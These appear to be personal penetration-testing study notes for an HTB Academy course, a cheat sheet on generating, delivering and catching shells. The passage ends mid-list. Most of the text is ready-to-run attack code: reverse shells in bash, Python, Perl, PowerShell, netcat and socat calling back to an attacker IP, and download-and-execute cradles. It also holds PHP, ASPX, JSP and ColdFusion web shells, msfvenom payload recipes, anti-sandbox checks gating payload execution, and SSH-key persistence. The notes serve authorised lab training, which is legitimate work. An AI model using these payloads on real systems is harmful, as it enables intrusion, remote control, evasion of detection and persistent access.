# Shells & Payloads

#shells #webshells #msfvenom #payloads #ReverseShell

## What is this?

Generate, deliver, and catch shells for initial access or post-exploitation command execution. Covers reverse/bind/web shells, msfvenom payload generation, listeners (netcat, pwncat-cs, socat), shell stabilization, and web shell deployment. Goal: interactive shell or RCE on the target. Covers Linux, macOS and Windows targets. Pairs with [[Class notes/HTB Academy/CPTS v2 (claude)/Exploit & File Transfers|Exploit & File Transfers]], [[Class notes/HTB Academy/CPTS v2 (claude)/Metasploit|Metasploit]], [[Class notes/HTB Academy/CPTS v2 (claude)/Command Injection|Command Injection]].

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Payloads & Shells/msfvenom\|msfvenom]] | Payload generation — executables, DLLs, shellcode, web shells |
| [[Tools/Payloads & Shells/metasploit\|metasploit]] | Framework — stagers, meterpreter listeners, post modules |
| [[Tools/Remote Access/Netcat\|netcat]] / `ncat` | Listener + raw reverse/bind shells |
| [[Tools/Remote Access/pwncat\|pwncat-cs]] | Advanced listener — auto TTY upgrade, file transfer (unmaintained since 2022 — install recipe below) |
| `penelope` | Maintained alternative listener — auto PTY upgrade, multi-session, built-in file server (`sudo apt install penelope`) |
| [[Tools/Remote Access/socat\|socat]] | Versatile relay — encrypted shells, port forwarding |
| [[Tools/File Transfer/SMBserver\|impacket-smbserver]] | SMB server for file staging to Windows targets |
| [[Tools/Payloads & Shells/HoaxShell\|HoaxShell]] | Obfuscated PowerShell reverse shell generator |
| [[Tools/Payloads & Shells/Nishang\|Nishang]] / [[Tools/Payloads & Shells/Antak\|Antak]] | PowerShell shells + ASPX PowerShell web console (`sudo apt install nishang` — not preinstalled) |
| [[Tools/Payloads & Shells/Laudanum\|Laudanum]] / [[Tools/Payloads & Shells/WhiteWinterWolf PHP Webshell\|WhiteWinterWolf]] | Ready-made web shells (Laudanum ships in `/usr/share/laudanum/` and `/usr/share/webshells/`) |
| [ConPtyShell](https://github.com/antonioCoco/ConPtyShell) | Fully interactive Windows reverse shell (Win10 1809+ / Server 2019+) |
| `revshells.com` | One-click reverse shell syntax for all languages (website) |

---

## Shell Types

| Type | Direction | Use case |
|------|-----------|----------|
| **Reverse shell** | Victim → Attacker | Attacker listens; victim connects back. Most common — bypasses inbound firewall rules. |
| **Bind shell** | Attacker → Victim | Victim listens; attacker connects. Useful when attacker can't receive connections. |
| **Web shell** | HTTP request → OS | Command execution through web app. Persistent but limited (no interactivity). |
| **Staged** | Two-stage delivery | Small stager pulls the rest from your handler. Smaller initial footprint — but **only a Metasploit handler can serve stage 2**; a plain `nc` listener catches the stager and the session dies. |
| **Stageless** | Single delivery | Whole payload in one file, no second download. Stageless `shell_*` payloads can be caught with plain `nc`. |

---

## Listeners

### Netcat

```bash
nc -lvnp 9001

# rlwrap for arrow keys / history (Windows shells)
rlwrap nc -lvnp 9001
```

### pwncat-cs (best for Linux — auto upgrades TTY)

```bash
# Install — pwncat-cs 0.5.4 (last release, 2022) does NOT run on Kali's Python 3.14 as-is:
#   - its pinned `packaging` imports distutils (removed in Python 3.12)
#   - its `zodburi` dependency imports pkg_resources (gone from current setuptools)
# A plain `pipx install pwncat-cs` installs but crashes on launch. Working recipe (lab-verified 2026-12-18):
uv tool install --python 3.11 --with 'setuptools<81' pwncat-cs     # uv fetches a managed 3.11

# Listen
pwncat-cs -lp 9001

# Connect to bind shell
pwncat-cs <target-ip> 9001
```

### penelope (maintained alternative)

Actively maintained, packaged in Kali, single Python file. It auto-upgrades to a PTY and handles several sessions at once. It also serves files over HTTP, so you don't need a separate `http.server`.

```bash
sudo apt install penelope
penelope -p 9001                 # listen on 0.0.0.0:9001
penelope -i tun0 -p 9001         # bind to the VPN interface only
penelope -a -p 9001              # also print sample reverse-shell one-liners for each interface
penelope -c <target-ip> -p 9001  # connect to a bind shell
penelope -s . -p 8001            # serve the current dir over HTTP (8001 per port convention)
```

### Metasploit multi/handler

```bash
msfconsole -q
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp    # match your payload
set LHOST tun0
set LPORT 9001
set ExitOnSession false
run -j    # run as background job, handle multiple sessions
```

---

## Linux Reverse Shells

Use [revshells.com](https://www.revshells.com/) to generate — set IP, port, shell type.

### Bash

```bash
bash -i >& /dev/tcp/10.10.14.x/9001 0>&1

# URL-encoded (for injection contexts)
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.14.x%2F9001%200%3E%261%22

# From command injection
$(bash -c 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1')
```

> [!warning] `>& /dev/tcp/...` is **bash-only** — `sh`/dash (and therefore **cron**, whose shell is `/bin/sh`) can't parse it and fails *silently*. Whenever the redirection is read by a non-bash shell (a cron line, a `#!/bin/sh` script, an `at`/scheduler `--command`), wrap it so bash parses its own redirection: `bash -c 'bash -i >& /dev/tcp/host/port 0>&1'`. Full explanation + the `SHELL=/bin/bash` alternative: [[Linux Priv Esc]] → Cron Jobs.

### Python

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.x",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

python2 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.x",9001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**PTY variant — fully interactive on connect** (use `pty.spawn` instead of `subprocess.call`, so you land in a real TTY with job control, `sudo`, `su`, tab-completion — no separate [[#TTY Upgrade (Linux)|TTY upgrade]] step):

```bash
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("10.10.14.x",9001));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```

> [!tip] Prefer the PTY variant when you can — `pty.spawn` allocates a pseudo-terminal at connect time, so the shell isn't the "dumb" pipe you get from `subprocess.call` (which hangs on `sudo`/`ssh`/`vi` and has no Ctrl-C). Still finish the upgrade with `stty raw -echo; fg` locally for full arrow-key/resize behavior — see [[#TTY Upgrade (Linux)|TTY Upgrade]]. When injecting through a shell that quotes aggressively (e.g. RCE via `subprocess.run(shell=True)`), the `[os.dup2(...) for f in(0,1,2)]` list-comprehension form avoids the semicolons/`for` loop that some quoting mangles.

### Perl

```bash
perl -e 'use Socket;$i="10.10.14.x";$p=9001;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.10.14.x",9001).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### PHP (CLI)

```bash
php -r '$sock=fsockopen("10.10.14.x",9001);exec("/bin/sh -i <&3 >&3 2>&3");'
```

> [!note] The `<&3` assumes the socket landed on file descriptor 3, which holds for `php -r` (0-2 are stdio). Inside a web server (PHP-FPM, mod_php) other descriptors are already open, so fd 3 is something else and the shell connects but stays silent. There, use msfvenom `php/reverse_php` or the Laudanum/pentestmonkey `php-reverse-shell.php`, which use `proc_open` and don't care about fd numbers.

### Netcat variants

```bash
# Standard (if -e is available)
nc -e /bin/sh 10.10.14.x 9001

# mkfifo (when -e not available)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.x 9001 >/tmp/f
```

### Socat (fully interactive — best option)

```bash
# Attacker listener (fully interactive)
socat file:`tty`,raw,echo=0 tcp-listen:9001

# Victim
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.x:9001
```

### Local shell escapes (not callbacks)

These spawn a shell **on the box you're already on** (GTFOBins-style). They're useful to break out of a restricted shell or a `sudo`-allowed binary, but they make no network connection. See [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc|Linux Priv Esc]] for the sudo/SUID versions.

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
vim -c ':!/bin/sh'
```

---

## macOS Reverse Shells

macOS looks like Linux, but the defaults differ in ways that break the usual one-liners:

| Thing | macOS default | Impact |
|---|---|---|
| Login shell | `zsh` (since 10.15) | `>& /dev/tcp/...` is bash syntax — call `bash` explicitly, or use zsh's own `ztcp` |
| `/bin/bash` | 3.2 (2007, GPLv2) | Old but has `/dev/tcp` — the bash one-liner works when invoked as `bash -c '...'` |
| `nc` | BSD netcat | No `-e` → use the mkfifo form |
| `python3` | `/usr/bin/python3` is a **stub** | Without Xcode Command Line Tools it pops a GUI "install developer tools?" dialog on the logged-in user's screen, and no shell comes back. Check with `xcode-select -p` first |
| `perl` | Still ships | Perl one-liner from the Linux section works |
| Script/PTY | BSD `script` | `script -q /dev/null /bin/bash` (argument order differs from util-linux) |

```bash
# bash (works from zsh because bash parses its own redirection)
bash -c 'bash -i >& /dev/tcp/10.10.14.x/9001 0>&1'

# zsh-native — no bash needed (zsh/net/tcp module ships with macOS zsh)
zsh -c 'zmodload zsh/net/tcp && ztcp 10.10.14.x 9001 && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'

# BSD nc, no -e
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/zsh -i 2>&1 | nc 10.10.14.x 9001 > /tmp/f
```

**Binary payloads** — pick the architecture first (`uname -m` → `arm64` on Apple Silicon, `x86_64` on Intel):

```bash
msfvenom -p osx/aarch64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f macho -o shell   # Apple Silicon
msfvenom -p osx/x64/shell_reverse_tcp     LHOST=10.10.14.x LPORT=9001 -f macho -o shell   # Intel
msfvenom -p osx/x64/meterpreter_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f macho -o met    # stageless Meterpreter (Mettle)

# On target:
curl -so /tmp/shell http://10.10.14.x:8001/shell && chmod +x /tmp/shell && /tmp/shell &
```

> [!warning] **Apple Silicon kills unsigned arm64 binaries** (`Killed: 9`). msfvenom's `osx/aarch64` Mach-O already carries an ad-hoc code signature (checked 2026-12-18, MSF 6.5.3: it has an `LC_CODE_SIGNATURE` load command). The x64 output has none and only runs on Apple Silicon if Rosetta 2 is installed. If you rebuild or patch a binary, re-sign it on the target with `codesign -s - -f /tmp/shell`; `codesign` ships with the base OS. Files fetched with `curl` get no `com.apple.quarantine` attribute, so Gatekeeper never checks them. A file downloaded through a browser or Mail does get the attribute and is blocked.

The TTY upgrade is the same as Linux, but use `script -q /dev/null /bin/bash` or `python3` only if CLT is present. Then `Ctrl+Z` → `stty raw -echo; fg`.

---

## Windows Reverse Shells

### PowerShell (most common)

```powershell
# Download cradle — fetches and runs shell.ps1 from your web server (not a shell by itself)
powershell -NoP -NonI -W Hidden -Exec Bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x:8001/shell.ps1')"

# One-liner (no download)
powershell -nop -noni -w hidden -ep bypass -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.x',9001);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Base64 encoded (-enc) — sidesteps quoting problems when the command passes through cmd/injection layers.
# -enc wants UTF-16LE ("Unicode"), not UTF-8. The whole command line is capped at 8191 chars.
$cmd = 'IEX(New-Object Net.WebClient).DownloadString("http://10.10.14.x:8001/shell.ps1")'
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cmd))
# Then:
powershell -ep bypass -enc <BASE64>
```

> [!warning] On a host with Defender real-time protection on, **AMSI flags this TCPClient one-liner by signature** (it's the most published PowerShell shell there is), and the session dies with "This script contains malicious content". HTB lab boxes usually have Defender off. On a real engagement, check first with `Get-MpComputerStatus | select RealTimeProtectionEnabled,AMSIRunning*`. If it's on, either catch a binary shell or treat the block as a finding (AV working as intended). Detail: [[Techniques/AV & EDR Evasion|AV & EDR Evasion]].

**Cross-platform base64 for `-enc`** — build it on Kali without needing pwsh:

```bash
echo -n 'IEX(New-Object Net.WebClient).DownloadString("http://10.10.14.x:8001/shell.ps1")' | iconv -t UTF-16LE | base64 -w0
```

### Nishang (PowerShell reverse shell framework)

```powershell
# On attacker — Nishang is NOT preinstalled on Kali (checked 2026-12-18): sudo apt install nishang
cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 .
# Add to end of file:
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.x -Port 9001

# On victim
IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x:8001/Invoke-PowerShellTcp.ps1')
```

### cmd.exe

```cmd
:: Using nc.exe (upload first — Kali ships it at /usr/share/windows-resources/binaries/nc.exe)
nc.exe -e cmd.exe 10.10.14.x 9001

:: Using PowerShell to download and execute
cmd /c powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x:8001/shell.ps1')"
```

### ConPTY Shell (fully interactive Windows)

Use [ConPtyShell](https://github.com/antonioCoco/ConPtyShell) for a fully interactive Windows shell with tab completion, colors, etc.

```powershell
# Attacker
stty raw -echo; (stty size; cat) | nc -lvnp 9001

# Victim — HTB/lab targets have no internet, so serve the script yourself
#   (attacker: wget https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1)
IEX(IWR http://10.10.14.x:8001/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell 10.10.14.x 9001
```

> [!note] ConPTY needs Windows 10 1809 / Server 2019 or later. On older builds ConPtyShell falls back to a plain netcat-style shell. Start the listener **before** the victim runs, because `stty size` is read once at connect time. Resize your terminal first, not after.

---

## Bind Shells & Encrypted Callbacks

The reverse shells above all assume the target can reach **you** on your chosen port. On a hardened target that assumption is often wrong — egress is firewalled, or a network sensor flags cleartext `sh` on the wire. Test egress *before* you burn the RCE, and switch to a bind shell or an encrypted callback when the plain reverse shell won't land.

### Egress testing — before you spend the RCE

A single-shot RCE is expensive. Confirm which outbound port actually reaches you first, so the shell you fire lands on the first try. From the target's dumb shell:

**Attacker side — watch for SYNs instead of running a listener per port.** A `tcpdump` on your VPN interface sees the probe arrive whether or not anything listens, so one command covers every port you sweep:

```bash
sudo tcpdump -ni tun0 'tcp[tcpflags] & tcp-syn != 0 and src host <target-ip>'
```

**Target side — read the exit code, not just success/fail.** With no listener, your box answers with a RST, so the probe fails *fast* with "connection refused". That still proves the port gets out. Only a **timeout** means something dropped it on the way.

```bash
# Linux (bash) — rc 0 = listener answered, 124 = timed out (filtered), anything else = refused (reached you)
for p in 443 53 80 8443 9001; do
  timeout 2 bash -c "echo > /dev/tcp/10.10.14.x/$p" 2>/dev/null; rc=$?
  case $rc in
    0)   echo "$p OPEN (listener answered)" ;;
    124) echo "$p filtered (timeout)" ;;
    *)   echo "$p reachable (refused = RST from your box)" ;;
  esac
done
```

```powershell
# Windows (PowerShell 5.1+) — same idea; Test-NetConnection works but takes ~20 s per closed port
foreach ($p in 443,53,80,8443,9001) {
  $c = New-Object Net.Sockets.TcpClient
  try { $ok = $c.ConnectAsync('10.10.14.x',$p).Wait(2000); "$p " + $(if ($ok) {'OPEN'} else {'filtered (timeout)'}) }
  catch { "$p reachable (refused)" } finally { $c.Close() }
}
```

> [!note] `/dev/tcp` is a **bash** builtin — it does not exist in `dash`/`sh`/`ash` (`cannot create /dev/tcp/... : Directory nonexistent`). Wrap each probe in `timeout` or a filtered port hangs the loop. If bash isn't present, fall back to `nc -zv -w2 10.10.14.x 443` or a one-off `curl`/`wget`. Caveat on "refused": a firewall configured to *reject* (send RST) instead of drop looks the same from the target side. The `tcpdump` on your box is the ground truth, because a probe only shows up there if it actually arrived. Exit codes lab-checked: refused → 1, blackholed → 124.

If **no** outbound port reaches you (strict egress, NAT with no inbound, air-gapped segment), stop trying reverse shells — pivot to a **bind shell**: the target listens, you connect *in*.

---

### Bind shells — target listens, you connect in

```bash
# --- Victim listens ---
# netcat with -e (netcat-traditional / nc.exe; OpenBSD nc has NO -e)
nc -lvnp 9001 -e /bin/bash

# mkfifo fallback when -e is unavailable (OpenBSD nc, busybox)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -lvnp 9001 > /tmp/f

# socat bind (upgradeable to full PTY — see TTY Upgrade below)
socat TCP-LISTEN:9001,reuseaddr,fork EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane
```

```bash
# --- Attacker connects in ---
nc -v <target-ip> 9001
socat FILE:`tty`,raw,echo=0 TCP:<target-ip>:9001    # interactive against the socat bind
```

For a Windows bind listener without a shell one-liner, generate one with msfvenom (verified payload name — `windows/x64/shell_bind_tcp`, options `LPORT`/optional `RHOST`):

```bash
msfvenom -p windows/x64/shell_bind_tcp LPORT=9001 -f exe -o bind.exe
# run bind.exe on the target, then from the attacker:
nc -v <target-ip> 9001         # or: msfconsole → use exploit/multi/handler
#                                        set payload windows/x64/shell_bind_tcp; set RHOST <target>
```

> [!warning] A bind shell needs the target's **inbound** port open. If a host firewall drops unsolicited inbound (default on modern Windows), the bind port is unreachable from off-host — a bind shell only helps when you've already got a foothold on the same segment, or the listen port rides a rule that's already open. Bind ports are also trivially found by anyone else scanning the box; kill the listener when you're done.

---

### Encrypted callbacks — TLS-wrapped shells

A plain reverse shell sends everything in cleartext: every command, every `cat` of a config file, every hash you dump. Anyone on the path can read it, and the client's network monitoring records it. On a real engagement that is client data crossing networks unencrypted. Wrap the channel in TLS so the session content stays confidential. socat and OpenSSL are on default Kali; ncat is a quick `apt install`.

**socat + OpenSSL.** Make a throwaway self-signed cert, then listen with `OPENSSL-LISTEN` / connect with `OPENSSL`. `verify=0` is what lets the peer accept the self-signed cert (leaving it out fails the handshake):

```bash
# Attacker: one-time throwaway cert (CN is arbitrary — verify=0 means nobody checks it)
openssl req -newkey rsa:2048 -nodes -x509 -days 30 \
  -subj '/CN=cdn.example.com' -keyout shell.key -out shell.crt
cat shell.key shell.crt > shell.pem        # socat wants key+cert in one file

# Attacker listener (TLS server holds the cert)
socat FILE:`tty`,raw,echo=0 OPENSSL-LISTEN:9001,cert=shell.pem,verify=0,fork

# Victim connects back over TLS (fully interactive PTY)
socat OPENSSL:10.10.14.x:9001,verify=0 EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane
# socat 1.8 prints "W refusing to set empty SNI host name" when you connect to a bare IP — harmless (add nosni to silence it)
```

Or flip it into an **encrypted bind shell** — target is the TLS server, you dial in:

```bash
# Victim listens (needs the cert on the target)
socat OPENSSL-LISTEN:9001,cert=shell.pem,verify=0,fork EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane
# Attacker connects in
socat FILE:`tty`,raw,echo=0 OPENSSL:<target-ip>:9001,verify=0
```

**ncat --ssl** (simplest option — on Kali it's a separate package now: `sudo apt install ncat`; on Windows it ships with the Nmap installer). In listen mode `--ssl` **auto-generates** a temporary 2048-bit cert, so there's nothing to create:

```bash
# Attacker listener — cert generated automatically
ncat --ssl -lvnp 9001

# Victim callback (-e execs the shell over the TLS channel)
ncat --ssl -e /bin/bash 10.10.14.x 9001         # Linux
ncat --ssl -e cmd.exe   10.10.14.x 9001         # Windows (ncat.exe uploaded)
```

If the target has **only stock OpenSSL** (no socat/ncat), you can still bring up a TLS shell against a `socat OPENSSL-LISTEN` / `ncat --ssl` listener with a fifo + `openssl s_client`:

```bash
# Victim — verified working against a socat OPENSSL-LISTEN catcher
rm -f /tmp/s; mkfifo /tmp/s
/bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect 10.10.14.x:9001 > /tmp/s
```

> [!tip] TLS protects the *content*, not the *metadata*. The session still shows up in NetFlow/Zeek as a connection from the target to your IP. A self-signed certificate is also visible to TLS-fingerprinting sensors (JA3/JA3S). So expect the blue team to see *that* a shell happened. That's fine, and it's often what the detection-testing part of the engagement wants to show. Encryption only stops them, and anyone else on the path, from reading *what* went over it. Use 443 when it's the port the egress test showed open. Related detection discussion: [[Techniques/AV & EDR Evasion|AV & EDR Evasion]].

---

## TTY Upgrade (Linux)

**When:** Dumb shell (no tab completion, can't use sudo, Ctrl+C kills shell).

### Method 1: Python pty (most common)

```bash
# Step 1: Spawn PTY on victim
python3 -c 'import pty; pty.spawn("/bin/bash")'
# or: python2 
python -c 'import pty;pty.spawn("/bin/bash")'

# Step 2: Background the shell
Ctrl+Z

# Step 3: Fix terminal on attacker
stty raw -echo; fg

# Step 4: After shell resumes, set vars
export TERM=xterm
export SHELL=/bin/bash

# Step 5 (optional): Match terminal size
# On attacker: stty size → note rows/cols
# On victim:
stty rows 50 cols 220
```

### Method 2: No Python? — PTY ladder

No `python`/`python3` is common. The thing that matters: does the tool **allocate a real PTY** (like python's `pty.spawn`, which includes the io-copy loop) or does it just **`exec` a shell** onto the same dumb pipe? Only the former is a real upgrade.

**Clean one-liner that allocates a real PTY — essentially the whole reliable set:**

```bash
script -qc /bin/bash /dev/null                 # util-linux — near-universal on Debian/Ubuntu
#   BSD/macOS arg order:  script -q /dev/null /bin/bash
expect -c 'spawn /bin/bash; interact'          # expect allocates a PTY
ruby -e 'require "pty";PTY.spawn("/bin/bash"){|r,w,p|Thread.new{loop{w.print STDIN.getc}};loop{STDOUT.print r.getc}}'
#   ^ Ruby's stdlib `pty` DOES work, but the one-liner is clunky (you write the copy loop) — prefer script/expect
```

Then finish exactly like Method 1: `Ctrl+Z` → `stty raw -echo; fg` → `export TERM=xterm`.

**No scripted PTY on the box → pull one over the wire, or drop a helper:** `socat` (Method 3) or a `pwncat-cs` listener (auto-upgrades, no victim-side command) both hand you a full PTY. Otherwise upload a prebuilt helper — a **static Go PTY binary** (`creack/pty`) or a static `socat`/`script` — because the "magic" is the copy loop those already contain.

> [!warning] **Bare `exec` is NOT a PTY.** `perl -e 'exec "/bin/bash";'` / `ruby -e 'exec "/bin/bash"'` just swap the process for bash on the *same dumb pipe* — no terminal. **Perl** needs the CPAN `IO::Pty`/`Expect` module for a real PTY (rarely preinstalled); **Go/C/.NET** have no clean one-liner (you'd compile a helper that runs `forkpty` + a select-loop). When you genuinely can't get a PTY, do the **stty-only half** — `Ctrl+Z` → `stty raw -echo; fg` → `export TERM=xterm` — for raw-mode/arrow-keys on the dumb pipe (but `sudo`/`ssh`/`su`/`vi` may still choke). **Windows target?** The PTY story there is [[Class notes/HTB Academy/CPTS v2 (claude)/Shells & Payloads#ConPTY Shell (fully interactive Windows)|ConPtyShell]], not any of these.

### Method 3: socat (fully interactive, no extra steps)

```bash
# Attacker
socat file:`tty`,raw,echo=0 tcp-listen:9001

# Victim
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.x:9001
```

> [!tip] **Even better than a stabilized TTY: drop an SSH key.** A reverse shell — even a fully upgraded one — still dies when the connection drops. If the box runs SSH (22) and you can write a user's home, append your public key to their `~/.ssh/authorized_keys` and log back in over SSH: a stable, fully-interactive session with no password (public-key auth ignores the account password entirely), and free persistence. Do this the moment the shell is stable. Full steps: [[Class notes/HTB Academy/CPTS v2 (claude)/Linux Priv Esc#Stabilize First — Drop an SSH Key (no password needed)|Linux Priv Esc → Drop an SSH Key]].

---

## Web Shells

### PHP

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php echo exec($_REQUEST['cmd']); ?>

# Password protected
<?php if($_GET['p']==='s3cr3t'){system($_GET['cmd']);} ?>

# POST-based — the command travels in the body, so it doesn't land in the URL / access log
<?php system($_POST['cmd']); ?>
```

**phpbash** — interactive web shell: [github.com/Arrexel/phpbash](https://github.com/Arrexel/phpbash)

**[[Tools/Payloads & Shells/WhiteWinterWolf PHP Webshell|WhiteWinterWolf PHP webshell]]** — feature-rich, file manager included.

**[[Tools/Payloads & Shells/Laudanum|Laudanum]]** — collection of web shells for multiple languages. Kali also has the `webshells` package (`/usr/share/webshells/{asp,aspx,cfm,jsp,perl,php}`), which includes the pentestmonkey `php-reverse-shell.php`:
```bash
ls /usr/share/laudanum/ /usr/share/webshells/
cp /usr/share/laudanum/php/php-reverse-shell.php .
# Edit $ip / $port, upload, browse to trigger
# Laudanum's interactive shells (shell.php, shell.aspx…) also IP-allowlist — add your tun0 IP or you get a blank page
```

### ASPX (.NET)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
    string cmd = Request["cmd"];
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
%>
```

### JSP (Java/Tomcat)

```jsp
<%-- Blind one-liner: no output, and exec(String) splits on spaces with NO shell — pipes/redirects don't work --%>
<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>

<%-- With output, through a shell. Windows Tomcat: use {"cmd.exe","/c",cmd} instead of bash --%>

<%
String cmd = request.getParameter("cmd");
Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash","-c",cmd});
java.io.InputStream is = p.getInputStream();
java.util.Scanner s = new java.util.Scanner(is).useDelimiter("\\A");
out.println(s.hasNext() ? s.next() : "");
%>
```

### Cold Fusion (CFM)

```cfm
<cfexecute name="cmd.exe" arguments="/c #url.cmd#" timeout="5" variable="output"/>
<cfoutput>#output#</cfoutput>
```

---

## msfvenom

### Staged vs Stageless

```text
linux/x64/shell_reverse_tcp          → stageless   (underscore: shell_reverse_tcp is one payload)
linux/x64/shell/reverse_tcp          → staged      (extra slash: stage "shell" + stager "reverse_tcp")
windows/x64/meterpreter_reverse_tcp  → stageless meterpreter
windows/x64/meterpreter/reverse_tcp  → staged meterpreter
```

**When to use which:**

| Situation | Use |
|---|---|
| No outbound internet on target (air-gapped, no DNS) | **Stageless** — full payload delivered in one shot |
| Payload size limit (email attachment, URL length, buffer) | **Staged** — small stager fits where full payload won't |
| Reliability is critical, C2 must work on first hit | **Stageless** — no second-stage download to fail |
| Listener is plain `nc` / penelope / pwncat | **Stageless `shell_*` only** — a staged payload connects, gets no stage 2, and dies |
| MSF multi/handler is your listener | Either — but `set PAYLOAD` must match **exactly** (staged vs stageless, arch). A mismatch shows a session opening and immediately closing |
| AV evasion priority | **Stageless** via a loader (Donut/ScareCrow) — more control over delivery than staged download |

### Anti-Sandbox Checks

Before connecting back, verify the target is a real host rather than an automated sandbox. Sandboxes typically have short execution timeouts, few processes, low RAM, and generic hostnames.

```powershell
# PowerShell — check for sandbox indicators before executing payload
$sandbox = $false

# Generic computer name
if ($env:COMPUTERNAME -match "^(WIN|DESKTOP|SANDBOX|MALTEST|CUCKOO|VIRUS|BOX)\d*$") { $sandbox = $true }

# Very low RAM (sandboxes usually allocate < 2-4 GB)
$ram = (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB   # Get-WmiObject doesn't exist in PowerShell 7
if ($ram -lt 2) { $sandbox = $true }

# Very few running processes (sandboxes often have < 20)
if ((Get-Process).Count -lt 20) { $sandbox = $true }

# No user activity — check last input time via GetLastInputInfo
# (advanced — skip in simple checks)

if (-not $sandbox) {
    # Execute payload
    IEX(New-Object Net.WebClient).DownloadString("http://10.10.14.x:8001/shell.ps1")
}
```

```bash
# Linux — basic sandbox check before callback
sandbox=0

# Fewer than 50 processes = likely sandbox
[ $(ps aux | wc -l) -lt 50 ] && sandbox=1

# Very low uptime = fresh sandbox detonation
[ $(awk '{print int($1)}' /proc/uptime) -lt 300 ] && sandbox=1

[ $sandbox -eq 0 ] && bash -i >& /dev/tcp/10.10.14.x/9001 0>&1
```

> [!note] Anti-sandbox checks matter most when using staged payloads against hardened targets where burning a C2 domain or IP is costly. For HTB labs, skip these — sandboxing isn't a factor.

### Common payloads

```bash
# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f elf -o shell.elf

# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f exe -o shell.exe

# Windows Meterpreter EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.x LPORT=9001 -f exe -o meter.exe

# PHP webshell
msfvenom -p php/reverse_php LHOST=10.10.14.x LPORT=9001 -f raw -o shell.php

# ASP
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f asp -o shell.asp

# ASPX
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f aspx -o shell.aspx

# JSP
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f raw -o shell.jsp

# WAR (Tomcat)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f war -o shell.war

# PowerShell — cmd/* payloads emit a COMMAND LINE (powershell.exe -nop -w hidden ... "..."), not a .ps1 script.
# Paste it into the RCE / cmd prompt; don't save it as .ps1 and IEX it.
msfvenom -p cmd/windows/powershell_reverse_tcp LHOST=10.10.14.x LPORT=9001 -f raw -o ps_cmd.txt

# Python — likewise a shell command (echo <b64> | python...), run it in sh, not with `python shell.py`
msfvenom -p cmd/unix/reverse_python LHOST=10.10.14.x LPORT=9001 -f raw -o py_cmd.txt

# DLL (for DLL hijacking)
